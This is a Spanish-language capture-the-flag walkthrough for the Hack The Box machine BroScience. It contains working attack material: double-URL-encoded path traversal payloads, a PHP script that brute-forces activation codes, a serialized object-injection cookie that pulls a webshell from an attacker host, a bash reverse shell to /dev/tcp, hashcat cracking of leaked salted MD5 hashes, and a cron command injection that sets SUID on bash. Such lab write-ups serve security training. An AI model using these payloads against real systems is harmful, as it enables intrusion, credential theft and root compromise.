___
Tags: #HTB #cwes #LFI #PHPObjectInjection #WeakTimestampRandomness #MD5Salted #InsecureCronJob #CommandInjection
___

# BroScience

## Información General

**- Dificultad:** Media <br>
**- Sistema operativo:** Linux <br>
**- Fecha de resolución:** 18/11/2026 <br>
**- Enlace:** [BroScience](https://app.hackthebox.com/machines/BroScience)

## Listado de Vulnerabilidades Identificadas

- **Inyección de Código Remoto vía Path Traversal y Deserialización Insegura (PHP Object Injection):** La aplicación web presentaba un fallo de control de acceso y lectura de archivos mediante el parámetro `path` en `includes/img.php`, el cual permitía saltos de directorio utilizando codificación doble en URL (`%252f`). Esto permitió leer ficheros de configuración sensibles como `db_connect.php` y explotar una deserialización insegura a través de la cookie `user-prefs` mediante métodos mágicos (`__wakeup`) para escribir una _webshell_ y lograr ejecución remota de comandos con el usuario `www-data`.
    
- **Predecibilidad Temporal en Códigos de Activación (`srand`):** El mecanismo de registro generaba los códigos de activación de 32 caracteres utilizando un generador de números pseudoaleatorios inicializado con la función `srand()` basada en la marca de tiempo exacta (`timestamp`) del servidor en el momento del registro, lo que permitía replicar la secuencia mediante fuerza bruta temporal para activar cuentas de usuario sin necesidad de acceso al correo electrónico.
    
- **Almacenamiento Débil de Contraseñas:** Las contraseñas de los usuarios en la base de datos PostgreSQL se encontraban cifradas utilizando únicamente el algoritmo MD5 combinado con una sal estática (`$db_salt = "NaCl"`), lo que facilitó su recuperación masiva y el descifrado de las credenciales de otros usuarios mediante herramientas de fuerza bruta como Hashcat.
    
- **Inyección de Comandos por Operaciones Inseguras en Tareas Programadas (Cron Job Command Injection):** El script automatizado de renovación de certificados de OpenSSL (`/opt/renew_cert.sh`) ejecutado periódicamente por el usuario `root` extraía el campo _Common Name_ (`commonName`) de los certificados sin la debida sanitización y lo evaluaba de forma insegura dentro de una orden de shell (`/bin/bash -c`). Esto permitió a un usuario con permisos de escritura en su directorio personal inyectar comandos arbitrarios y escalar privilegios al modificar los permisos de un binario del sistema para obtener una shell interactiva como `root`.

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.228.129**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.228.129
```

<p align="center">
<img src="images/BroScience ping.png" width="600" alt="Resultado de Nmap">
</p>

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.228.129
```

<p align="center">
<img src="images/BroScience nmap.png" width="600" alt="Resultado de Nmap">
</p>

| Open port | Service  | Version                                       |
| --------- | -------- | --------------------------------------------- |
| 22        | ssh      | OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0) |
| 80        | http     | Apache httpd 2.4.54                           |
| 443       | ssl/http | Apache httpd 2.4.54 ((Debian))                |

Podemos apreciar que esta máquina tiene el dominio **broscience.htb** que se registrará en el fichero **/etc/hosts**

### Website - 80

Visitando la página `https://broscience.htb/` nos encontramos lo siguiente: 

<p align="center">
<img src="images/BroScience LOGIN.png" width="600" alt="Resultado de Nmap">
</p>

Se encuentra el apartado **LOG IN**, se puede apreciar que se puede crear una cuenta:

<p align="center">
<img src="images/BroScience register.png" width="600" alt="Resultado de Nmap">
</p>

Una vez creado, se nos enviará un codigo de activación al correo (código que nunca llega). Se investiga otra forma de como conseguir ese código. 

<p align="center">
<img src="images/BroScience link.png" width="600" alt="Resultado de Nmap">
</p>

Se procede a inspeccionar el código fuente de la página señalando unas de las imágenes, se encuentra la siguiente url `includes/img.php?path=bench.png` se podria intentar un **LFI**

<p align="center">
<img src="images/BroScience src.png" width="600" alt="Resultado de Nmap">
</p>

#### Fuerza bruta de directorios

Se ejecutará `feroxbuster` contra el sitio e incluiré `-x php` ya que sé que el sitio es PHP. Hay un montón de carpetas y cosas que no parecen interesantes, así que lo detendré y reiniciaré con `--no-recursion` , e incluso así, hay muchas:

```
feroxbuster -u https://broscience.htb -x php -k --no-recursion
```

Lo interesante aquí es `activate.php`

<p align="center">
<img src="images/BroScience feroxbuster.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como www-data

### File Read in img.php

Al visitar `/includes/img.php` se devuelve una página que indica que falta el parámetro `path` :

<p align="center">
<img src="images/BroScience imgphp.png" width="600" alt="Resultado de Nmap">
</p>

Se intenta visitar cualquier cosa con `../` en la ruta, simplemente devuelve "Attack detected":ç

```
https://broscience.htb/includes/img.php?path=../../../../../../etc/passwd
```

<p align="center">
<img src="images/BroScience attack detected.png" width="600" alt="Resultado de Nmap">
</p>

Sin embargo, usando doble codificación URL, el servidor ya no se queja

Explicación de la técnica de **codificación doble en URL** que se emplea habitualmente en pruebas de seguridad para burlar filtros y validaciones; el navegador interpreta `%25` como un `%`, transformándolo en `%2f`, y al llegar al servidor backend se decodifica por segunda vez convirtiéndose en una barra inclinada (`/`), lo que permite ejecutar un ataque de salto de directorio o _Path Traversal_ (`../`) para acceder a archivos.

```
https://broscience.htb/includes/img.php?path=..%252fimages/bench.png
```

<p align="center">
<img src="images/BroScience imagenvisualziar.png" width="600" alt="Resultado de Nmap">
</p>

Desde burpsuite llevaremos acabo el lfi hacia el archivo **/etc/passwd**

```
GET /includes/img.php?path=%252e%252e/%252e%252e/%252e%252e/%252e%252e/etc%252fpasswd HTTP/1.1
```

<p align="center">
<img src="images/BroScience burpsuite.png" width="600" alt="Resultado de Nmap">
</p>

Para activar nuestra cuenta, podemos echar un vistazo a `activate.php`:

```
GET /includes/img.php?path=%252e%252e/activate.php HTTP/1.1
```

<p align="center">
<img src="images/BroScience activapte.php.png" width="600" alt="Resultado de Nmap">
</p>

### Analizando activate.php

Este script PHP se encarga de procesar la activación de cuentas mediante un parámetro GET llamado `code`. Primero verifica que el código recibido cumpla con el formato exacto de 32 caracteres alfanuméricos mediante una expresión regular, después consulta una base de datos PostgreSQL utilizando una sentencia preparada (`pg_execute`) para comprobar si existe dicho código y si la cuenta aún no está activada, y en caso afirmativo actualiza el estado de la cuenta a activada (`TRUE`), mostrando mensajes informativos en pantalla según el resultado. Para conseguir o replicar el código de activación válido, debes tener en cuenta que estos códigos son generados de manera pseudoaleatoria mediante la función `srand()` usando como semilla (_seed_) la marca de tiempo exacta (`timestamp`) del momento en que se registró el usuario, por lo que la forma de obtenerlo es mediante un script de fuerza bruta temporal que recorra las marcas de tiempo de los segundos cercanos a la petición para coincidir con la secuencia exacta de `rand()`.

```php
<?php
session_start();

// Check if user is logged in already
if (isset($_SESSION['id'])) {
    header('Location: /index.php');
}

if (isset($_GET['code'])) {
    // Check if code is formatted correctly (regex)
    if (preg_match('/^[A-z0-9]{32}$/', $_GET['code'])) {
        // Check for code in database
        include_once 'includes/db_connect.php';

        $res = pg_prepare($db_conn, "check_code_query", 'SELECT id, is_activated::int FROM users WHERE activation_code=$1');
        $res = pg_execute($db_conn, "check_code_query", array($_GET['code']));

        if (pg_num_rows($res) == 1) {
            // Check if account already activated
            $row = pg_fetch_row($res);
            if (!(bool)$row[1]) {
                // Activate account
                $res = pg_prepare($db_conn, "activate_account_query", 'UPDATE users SET is_activated=TRUE WHERE id=$1');
                $res = pg_execute($db_conn, "activate_account_query", array($row[0]));
                
                $alert = "Account activated!";
                $alert_type = "success";
            } else {
                $alert = 'Account already activated.';
            }
        } else {
            $alert = "Invalid activation code.";
        }
    } else {
        $alert = "Invalid activation code.";
    }
} else {
    $alert = "Missing activation code.";
}
?>

<html>
    <head>
        <title>BroScience : Activate account</title>
        <?php include_once 'includes/header.php'; ?>
    </head>
    <body>
        <?php include_once 'includes/navbar.php'; ?>
        <div class="uk-container uk-container-xsmall">
            <?php
            // Display any alerts
            if (isset($alert)) {
            ?>
                <div uk-alert class="uk-alert-<?php if(isset($alert_type)){echo $alert_type;}else{echo 'danger';} ?>">
                    <a class="uk-alert-close" uk-close></a>
                    <?=$alert?>
                </div>
            <?php
            }
            ?>
        </div>
    </body>
</html>
```

### Explotación

#### POC (Conseguir el código para activar la cuenta)

En primer lugar con la ayuda de la IA, se creará el siguiente script:

```
<?php
function generate_activation_code($t) {
    $chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890";
    srand($t);
    $activation_code = "";
    for ($i = 0; $i < 32; $i++) {
        $activation_code = $activation_code . $chars[rand(0, strlen($chars) - 1)];
    }
    return $activation_code;
}

// Toma el timestamp del momento actual
$tiempo_registro = time(); 

echo "<h3>Buscando el código y activando la cuenta en BroScience...</h3>";

// Configuramos el contexto para permitir conexiones HTTPS autofirmadas (como las de HTB)
$context = stream_context_create([
    "ssl" => [
        "verify_peer" => false,
        "verify_peer_name" => false,
    ]
]);

$encontrado = false;

// Probamos un margen de 3 minutos hacia atrás y hacia adelante (360 segundos)
for ($t = ($tiempo_registro - 180); $t <= ($tiempo_registro + 180); $t++) {
    $codigo = generate_activation_code($t);
    $url = "https://broscience.htb/activate.php?code=" . $codigo;
    
    // Realizamos la petición HTTP con file_get_contents
    $response = @file_get_contents($url, false, $context);
    
    // Si la respuesta del servidor confirma que la cuenta se activó o ya estaba activa
    if ($response !== false && (strpos($response, 'Account activated!') !== false || strpos($response, 'Account already activated.') !== false)) {
        echo "<p style='color:green; font-weight:bold;'>¡ÉXITO! Cuenta aprobada correctamente.</p>";
        echo "Timestamp del servidor: $t<br>";
        echo "Código válido: <code>$codigo</code><br>";
        echo "Enlace de activación exitoso: <a href='$url' target='_blank'>$url</a>";
        $encontrado = true;
        break;
    }
}

if (!$encontrado) {
    echo "<p style='color:red;'>No se encontró el código en el rango de tiempo actual. Asegúrate de registrarte justo antes de recargar esta página.</p>";
}
?>
```

Este script de PHP automatiza la explotación de una vulnerabilidad de predecibilidad temporal por salto de semilla (`srand`) iterando a través de un rango de marcas de tiempo (_timestamps_) cercanas al momento actual para regenerar el código de activación exacto de 32 caracteres, y posteriormente realiza peticiones HTTP seguras ignorando certificados autofirmados hacia el endpoint de la plataforma (`activate.php`) para probar los códigos de forma consecutiva hasta hallar una respuesta exitosa que apruebe y active la cuenta automáticamente.

Este script se guardará solo en una carpeta, luego se compartirá con este comando:

```
php -S localhost:8000
```

Este comando inicia el **servidor web integrado de desarrollo de PHP**, el cual pone en marcha un servidor HTTP local en el puerto `8000` de mi máquina utilizando el directorio actual como raíz, permitiéndote ejecutar y probar scripts de PHP en tu navegador de forma rápida.

Por otro lado, en el navegador dejamos preparado la siguiente url `http://localhost:8000/crack.php` La idea es que cuando el script acierte con el código justo cuando la cuenta se ha creado, aparezca.

Todo lo anterior debería de estar activado, esto que comento es muy importante!!!: Lo que viene después es registrar nuevamente la cuenta:

<p align="center">
<img src="images/BroScience dsa2.png" width="600" alt="Resultado de Nmap">
</p>

**Ahora solo sería cuesto de tiempo que se active solo la cuenta**, se puede ir visualizando el siguiente enlace, ten en cuenta que el **id** varía según el número de cuenta que ya lleves creado, en mi caso, es la tercera cuenta que llevo probando.

```
https://broscience.htb/user.php?id=8
```

<p align="center">
<img src="images/BroScience yes.png" width="600" alt="Resultado de Nmap">
</p>

Visualizamos nuevamente la url `http://localhost:8000/crack.php`

<p align="center">
<img src="images/BroScience codigo.png" width="600" alt="Resultado de Nmap">
</p>

Se ha conseguido entrar como **dsa2** en la pagina web de **BroScience**

<p align="center">
<img src="images/BroScience dsa2-1.png" width="600" alt="Resultado de Nmap">
</p>

### RCE

#### user-prefs

**¿Qué es el user-prefs?**

_El parámetro`user-prefs` en este contexto de la aplicación es un mecanismo de almacenamiento del lado del cliente utilizado para guardar las preferencias personalizadas del usuario (como el tema visual de la interfaz) mediante un objeto serializado en PHP, el cual, al ser deserializado de forma insegura por el servidor sin una correcta validación, abre la puerta a ataques de inyección de objetos para lograr la ejecución remota de código_

La aplicación web toma los datos de esa cookie, los deserializa en PHP para saber las preferencias del usuario (como el tema visual, que en la imagen muestra `light`). Cuando una aplicación confía en datos controlados por el usuario para deserializarlos sin medidas de seguridad, se produce la vulnerabilidad de **PHP Object Injection**.

<p align="center">
<img src="images/BroScience user-prefer.png" width="600" alt="Resultado de Nmap">
</p>

`echo Tzo5OiJVc2VyUHJlZnMiOjE6e3M6NToidGhlbWUiO3M6NToibGlnaHQiO30%3D | base64 -d`

<p align="center">
<img src="images/BroScience cosicas.png" width="600" alt="Resultado de Nmap">
</p>

#### Generar payload serializado

Este script de PHP genera un objeto malicioso serializado y codificado en Base64 diseñado para explotar una vulnerabilidad de inyección de objetos; para ello, define clases con métodos mágicos como `__wakeup()` que se activan automáticamente al deserializar los datos, obligando al servidor víctima a descargar el contenido de una **webshell** desde la IP del atacante y a escribirlo en un archivo local (`./cmd.php`) para lograr la ejecución remota de comandos. Se guardará el script como **serialized_rce_gen.php**

```
<?php

class Avatar {
    public $imgPath;

    public function __construct($imgPath) {
        $this->imgPath = $imgPath;
    }

    public function save($tmp) {
        $f = fopen($this->imgPath, "w");
        fwrite($f, file_get_contents($tmp));
        fclose($f);
    }
}

class AvatarInterface {
    public $tmp;
    public $imgPath;

    public function __wakeup() {
        $a = new Avatar($this->imgPath);
        $a->save($this->tmp);
    }
}

$avatar_interface = new AvatarInterface();
$avatar_interface->tmp = "http://10.10.14.157/cmd.php";
$avatar_interface->imgPath = "./cmd.php";
$cookie = base64_encode(serialize($avatar_interface));
echo $cookie;
?>
```

Ejecutar esto da una cookie:

```
php serialized_rce_gen.php | base64 -d

php serialized_rce_gen.php
```

<p align="center">
<img src="images/BroScience php.png" width="600" alt="Resultado de Nmap">
</p>

Luego, se llevará acabo este comando `python -m http.server 80`. Luego la cookie `TzoxNToiQXZhdGFySW50ZXJmYWNlIjoyOntzOjM6InRtcCI7czoyNzoiaHR0cDovLzEwLjEwLjE0LjE1Ny9jbWQucGhwIjtzOjc6ImltZ1BhdGgiO3M6OToiLi9jbWQucGhwIjt9` se sustituirá en **Storage** - **Cookies** - **user-prefs**

<p align="center">
<img src="images/BroScienceuser.prefers123.png" width="600" alt="Resultado de Nmap">
</p>

#### Webshell

Se creará el archivo **cmd.php**:

<p align="center">
<img src="images/BroScience cmd.php.png" width="600" alt="Resultado de Nmap">
</p>

Para probar si ha funcionado en el navegador se escribe lo siguiente, `https://broscience.htb/cmd.php?cmd=id`

<p align="center">
<img src="images/BroScience id.png" width="600" alt="Resultado de Nmap">
</p>

#### Shell

Se escribe el siguiente comando en el navegador 

```
https://broscience.htb/cmd.php?cmd=bash -c 'bash -i >%26 /dev/tcp/10.10.14.157/4445 0>%261'
```

Luego, en la terminal activamos el puerto de escucha.

```
nc -lvnp 4445
```

<p align="center">
<img src="images/BroScience wwdata.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como Bill

### TTY

```
python3 -c "import pty;pty.spawn('/bin/bash')"
```

**control z**

```
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
```

```
stty rows 44 columns 184
```

Con este comando pongo la terminal al usar nano más grande.

### Enumeration

Hay un usuario con un directorio personal en la máquina, bill, y tiene `user.txt` , pero todavía no puedo leerlo:

<p align="center">
<img src="images/BroScience denied.png" width="600" alt="Resultado de Nmap">
</p>

Recuerdo que todavía me quedan por leer archivos como el de **db.connect.php**.

```
GET /includes/img.php?path=%252e%252e/user.php HTTP/1.1
```

<p align="center">
<img src="images/BroScience aaa+.png" width="600" alt="Resultado de Nmap">
</p>

Leyendo el archivo **db_connect.php** me encuentro unas credenciales para usar en la bbdd, como estamos dentro del sistema, pues se va a intentar si funciona.

```
GET /includes/img.php?path=..%252fincludes/db_connect.php HTTP/1.1
```

```
<?php
$db_host = "localhost";
$db_port = "5432";
$db_name = "broscience";
$db_user = "dbuser";
$db_pass = "RangeOfMotion%777";
$db_salt = "NaCl";

$db_conn = pg_connect("host={$db_host} port={$db_port} dbname={$db_name} user={$db_user} password={$db_pass}");

if (!$db_conn) {
    die("<b>Error</b>: Unable to connect to database");
}
?>
```

<p align="center">
<img src="images/BroScience gr.png" width="600" alt="Resultado de Nmap">
</p>

```
psql -U dbuser -d broscience -h localhost

\list
```

<p align="center">
<img src="images/BroScience broscience.png" width="600" alt="Resultado de Nmap">
</p>

Tiene tres tablas:

```
\dt
```

<p align="center">
<img src="images/BroScience dt.png" width="600" alt="Resultado de Nmap">
</p>

La tabla `users` tiene cinco usuarios además de la cuenta que creé:

```
select * from users;
```

<p align="center">
<img src="images/BroScience users.png" width="600" alt="Resultado de Nmap">
</p>

Desafortunadamente, ninguno de ellos se encuentra en [crackstation.net](https://crackstation.net/):

<p align="center">
<img src="images/BroScience cracks.png" width="600" alt="Resultado de Nmap">
</p>

### Descifrando hashes

El problema es que los _hashes_ tienen sal, que es `$db_salt = NaCl";` (aparece en `includes/registration.php`):

```
GET /includes/img.php?path=%252e%252e/register.php HTTP/1.1
```

Este fragmento de código en PHP prepara y ejecuta una consulta parametrizada en una base de datos PostgreSQL para registrar un nuevo usuario, insertando de forma segura su nombre de usuario, correo electrónico, el código de activación y una contraseña cifrada mediante el algoritmo MD5 combinando una cadena de sal (_salt_) con la contraseña en texto plano para protegerla frente a ataques.

```
$res = pg_prepare($db_conn, "create_user_query", 'INSERT INTO users (username, password, email, activation_code) VALUES ($1, $2, $3, $4)');

$res = pg_execute($db_conn, "create_user_query", array($_POST['username'], md5($db_salt . $_POST['password']), $_POST['email'], $activation_code));
```

<p align="center">
<img src="images/BroScience grr.png" width="600" alt="Resultado de Nmap">
</p>

`$db_salt` está definido en `db_connect.php` :

```
GET /includes/img.php?path=..%252fincludes/db_connect.php HTTP/1.1
```

<p align="center">
<img src="images/BroScience NaCl.png" width="600" alt="Resultado de Nmap">
</p>

### Formateo de hashes

`hashcat` tiene un modo en el que leerá el hash y la sal separados por `:` . Usaré `||` en postgres para concatenar cadenas y generar una lista fácil de copiar:

```
select username || ':' || password || ':NaCl' from users;
```

<p align="center">
<img src="images/BroScience asdasd.png" width="600" alt="Resultado de Nmap">
</p>

Le pasaré ese archivo a `hashcat` y dejaré que intente reconocer el formato del hash. El flag `--user` le indica a `hashcat` que separe la cadena anterior al primer `:` como nombre de usuario. Encuentra varios formatos de hash posibles y muestra una tabla con ellos, pidiéndome que lo vuelva a ejecutar especificando qué modo usar:

```
hashcat hashes.txt --user /usr/share/wordlists/rockyou.txt
```

<p align="center">
<img src="images/BroScience 20.png" width="600" alt="Resultado de Nmap">
</p>

El modo 20, `md5($salt.$pass)`, parece corresponder a este caso. Descifra tres de ellos:

```
hashcat hashes.txt --user -m 20 /usr/share/wordlists/rockyou.txt
```

Ejecutarlo con `--show` en lugar de una lista de palabras mostrará los resultados con los nombres de usuario:

```
hashcat hashes.txt --user -m 20 --show
```

<p align="center">
<img src="images/BroScience hashcat.png" width="600" alt="Resultado de Nmap">
</p>

### Shell

Cambiamos la sesión a Bill con la contraseña **iluvhorsesandgym**, y conseguimos su flag.

```
su - bill
```

<p align="center">
<img src="images/BroScience billfalg.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

### PSPY

Para conseguir algo nos tendremos que descargar el programa [pspy](https://github.com/DominicBreuker/pspy)

<p align="center">
<img src="images/BroScience 64.png" width="600" alt="Resultado de Nmap">
</p>

**¿Qué es el programa pspy?**

_**Pspy** es una herramienta de monitorización de procesos diseñada principalmente para entornos de auditoría de seguridad y pruebas de penetración (como máquinas Linux), la cual permite espiar y listar comandos ejecutados por otros usuarios, scripts del sistema o tareas cron en tiempo real **sin necesidad de contar con privilegios de root**_

Una vez descargado, se realiza el siguiente comando `python3 -m http.server 81` donde tendremos guardado el archivo **pspy64**. Luego, en la maquina objetivo situado en **/tm** nos descargamos la herramienta `wget http://10.10.14.157:81/pspy64`

Le damos permiso de ejecución `chmod +x pspy64` y lanzamos la herramienta `./pspy64s`

Parece que ejecuta `/opt/renew_cert.sh` en `/home/bill/Certs/broscience.crt` . El directorio `Certs` sí existe en el directorio home de bill, pero está vacío.

<p align="center">
<img src="images/BroScience opt.png" width="600" alt="Resultado de Nmap">
<img src="images/BroScience crts.png" width="600" alt="Resultado de Nmap">
</p>

Se visita la ruta `/opt/renew_cert.sh`:

Este script de Bash automatiza la renovación de certificados SSL comprobando si caducan en menos de un día, y en caso afirmativo, extrae los campos del sujeto (_subject_) del certificado original mediante `openssl` y `grep` para generar uno nuevo autofirmado de manera automatizada inyectando los datos a través de una redirección de entrada (`<<<`) y moviéndolo a una ruta final; la vulnerabilidad principal que presenta radica en un fallo de **secuestro de ruta o manipulación insegura de ficheros/variables** (insecure file operations), ya que utiliza variables extraídas directamente del certificado (`$commonName`) sin sanitizar dentro de comandos del sistema como `/bin/bash -c "mv /tmp/temp.crt /home/bill/Certs/$commonName.crt"`, lo que permitiría a un atacante con permisos de escritura en el certificado o capaz de controlar su contenido inyectar órdenes arbitrarias (Command Injection) que se ejecutarían con los privilegios de root al ser lanzado el script por una tarea programada (_cron_).

```bash
#!/bin/bash

if [ "$#" -ne 1 ] || [ $1 == "-h" ] || [ $1 == "--help" ] || [ $1 == "help" ]; then
    echo "Usage: $0 certificate.crt";
    exit 0;
fi

if [ -f $1 ]; then

    openssl x509 -in $1 -noout -checkend 86400 > /dev/null

    if [ $? -eq 0 ]; then
        echo "No need to renew yet.";
        exit 1;
    fi

    subject=$(openssl x509 -in $1 -noout -subject | cut -d "=" -f2-)

    country=$(echo $subject | grep -Eo 'C = .{2}')
    state=$(echo $subject | grep -Eo 'ST = .*,')
    locality=$(echo $subject | grep -Eo 'L = .*,')
    organization=$(echo $subject | grep -Eo 'O = .*,')
    organizationUnit=$(echo $subject | grep -Eo 'OU = .*,')
    commonName=$(echo $subject | grep -Eo 'CN = .*,?')
    emailAddress=$(openssl x509 -in $1 -noout -email)

    country=${country:4}
    state=$(echo ${state:5} | awk -F, '{print $1}')
    locality=$(echo ${locality:3} | awk -F, '{print $1}')
    organization=$(echo ${organization:4} | awk -F, '{print $1}')
    organizationUnit=$(echo ${organizationUnit:5} | awk -F, '{print $1}')
    commonName=$(echo ${commonName:5} | awk -F, '{print $1}')

    echo $subject;
    echo "";
    echo "Country     => $country";
    echo "State       => $state";
    echo "Locality    => $locality";
    echo "Org Name    => $organization";
    echo "Org Unit    => $organizationUnit";
    echo "Common Name => $commonName";
    echo "Email       => $emailAddress";

    echo -e "\nGenerating certificate...";
    openssl req -x509 -sha256 -nodes -newkey rsa:4096 -keyout /tmp/temp.key -out /tmp/temp.crt -days 365 <<<"$country
    $state
    $locality
    $organization
    $organizationUnit
    $commonName
    $emailAddress
    " 2>/dev/null

    /bin/bash -c "mv /tmp/temp.crt /home/bill/Certs/$commonName.crt"
else
    echo "File doesn't exist"
    exit 1;
```

### Command inyection

Se va a crear un certificado en `/home/bill/Certs/broscience.crt` con `chmod 4755 /bin/bash` como _Common Name_, de modo que `root` transforma Bash en un binario SUID:

```
openssl req -x509 -sha256 -nodes -newkey rsa:4096 -keyout /tmp/temp.key -out Certs/broscience.crt -days 1
```

<p align="center">
<img src="images/BroScience bibbash.png" width="600" alt="Resultado de Nmap">
</p>

Después de unos minutos se consigue el binario SUID para el fichero `/bin/bash`

```
ls -l /bin/bash
```

<p align="center">
<img src="images/BroScience binbashsdaas.png" width="600" alt="Resultado de Nmap">
</p>

Activamos la sesión de root

```
bash -p
```

<p align="center">
<img src="images/BroScience id-1.png" width="600" alt="Resultado de Nmap">
</p>

Se lee la flag de root.txt

```
cat /root/root.txt
```

<p align="center">
<img src="images/BroScience flag root.png" width="600" alt="Resultado de Nmap">
</p>

## Conclusión

La superación de esta máquina demuestra la criticidad de encadenar múltiples vectores de seguridad aparentemente aislados (desde fallos en la validación de entradas web y debilidades criptográficas en la gestión de sesiones y hashes, hasta malas prácticas en scripts de mantenimiento automatizados con privilegios elevados). La explotación combinada de estas brechas evidenció cómo una deficiente sanitización de parámetros controlados por el usuario en tareas del sistema (_cron jobs_) puede comprometer por completo la integridad y confidencialidad de una infraestructura Linux.